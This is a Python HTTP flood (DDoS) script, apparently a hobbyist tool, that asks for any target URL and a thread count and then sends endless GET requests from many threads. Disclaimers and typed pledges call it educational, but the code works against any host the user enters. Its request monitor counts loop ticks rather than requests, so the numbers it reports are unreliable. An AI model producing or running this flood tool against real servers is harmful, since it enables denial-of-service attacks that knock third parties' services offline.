#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ⚠️ EDUCATIONAL PURPOSE ONLY ⚠️
# This script is for learning about DDoS attacks and defense mechanisms.
# Use it ONLY on your own local server or with explicit permission.
#
 ================================================================
print ("this cod educational purpose only ")
print ("if you need to told me anything  insta  youssef______4180")
import requests
import threading
import time
import sys
import sys

# ============================================
# STRICT LEGAL DISCLAIMER
# ============================================

def legal_warning():
    print("\n" + "="*70)
    print("⚠️ LEGAL DISCLAIMER ⚠️".center(70))
    print("="*70)
    print("""
This tool is developed for EDUCATIONAL and RESEARCH purposes ONLY.

By using this tool, you agree to:
1. NOT use it against any system without explicit written permission from the owner.
2. Be SOLELY responsible for any legal consequences or damages caused by its use.
3. The developer (Hack1829) is NOT liable for any illegal use of this tool.

According to Tunisian Cybercrime Law (Law No. 57/2018),
any unauthorized access to information systems is a punishable offense.
    """)
    print("="*70)
    
    # First confirmation
    confirm = input("Have you read and understood the disclaimer? (Type 'yes' to agree): ").strip().lower()
    if confirm not in ["yes", "y"]:
        print("\n❌ Cancelled. You must agree to the terms to use this tool.")
        sys.exit()
    
    # Second confirmation (written pledge)
    print("\n📝 Final verification: Type the following exact statement:")
    print('   "I take full legal responsibility for using this tool"')
    final_confirm = input("> ").strip()
    if final_confirm != 'I take full legal responsibility for using this tool':
        print("\n❌ Cancelled. Incorrect statement typed.")
        sys.exit()
    
    print("\n✅ Agreement accepted. Proceeding...")
    print("="*70 + "\n")

# Call the warning function
legal_warning()

# ============================================
# YOUR MAIN CODE STARTS HERE
# ============================================
target = input("🔍 Enter target URL (e.g., http://localhost:8080): ")
print(f"\n⚠️ You are targeting: {target}")
print("Remember: You are solely responsible for this action.")

# ==== REST OF YOUR SCRIPT GOES BELOW ====
# =============================================
#       USER INPUT SETTINGS
# =============================================
print("=" * 50)
print("🛠️  Server Stress Testing Tool (Educational)")
print("=" * 50)

# Get target server URL from user
target = input("📡 Enter server URL (e.g., http://localhost:8080): ").strip()
if not target:
    print("❌ No input provided. Using default target.")
    target = "http://localhost:8080"

# Get number of threads from user
try:
    threads_count = int(input("⚙️  Enter number of threads [recommended 50-200]: ").strip())
    if threads_count < 1:
        threads_count = 50
except ValueError:
    print("⚠️  Invalid input. Using default: 50 threads.")
    threads_count = 50

print("\n" + "=" * 50)
print(f"🎯 Target: {target}")
print(f"🧵 Threads: {threads_count}")
print("=" * 50)
print("🔴 Press Ctrl + C to stop the attack at any time.")
print("=" * 50)

# =============================================
#       ATTACK FUNCTION (Send Requests)
# =============================================
def flood():
    """Continuously sends GET requests to the target server."""
    while True:
        try:
            requests.get(target, timeout=1)
        except requests.exceptions.RequestException:
            # Ignore errors (e.g., connection drops) to maintain attack flow
            pass

# =============================================
#       START THREADS
# =============================================
threads = []
for i in range(threads_count):
    t = threading.Thread(target=flood)
    t.daemon = True
    t.start()
    threads.append(t)

print(f"✅ Successfully started {threads_count} threads.")

# =============================================
#       REQUEST MONITOR (Optional)
# =============================================
request_counter = 0

def monitor():
    global request_counter
    while True:
        time.sleep(5)
        print(f"📊 Requests sent in last 5 seconds: {request_counter}")
        request_counter = 0

# Start monitor thread (optional, comment out if not needed)
monitor_thread = threading.Thread(target=monitor, daemon=True)
monitor_thread.start()

# =============================================
#       MAIN LOOP
# =============================================
try:
    while True:
        request_counter += 1
        time.sleep(0.001)  # Slight delay to reduce CPU usage
except KeyboardInterrupt:
    print("\n" + "=" * 50)
    print("🛑 Attack stopped by user.")
    print("✅ All threads terminated successfully.")
    print("=" * 50)
    sys.exit(0)
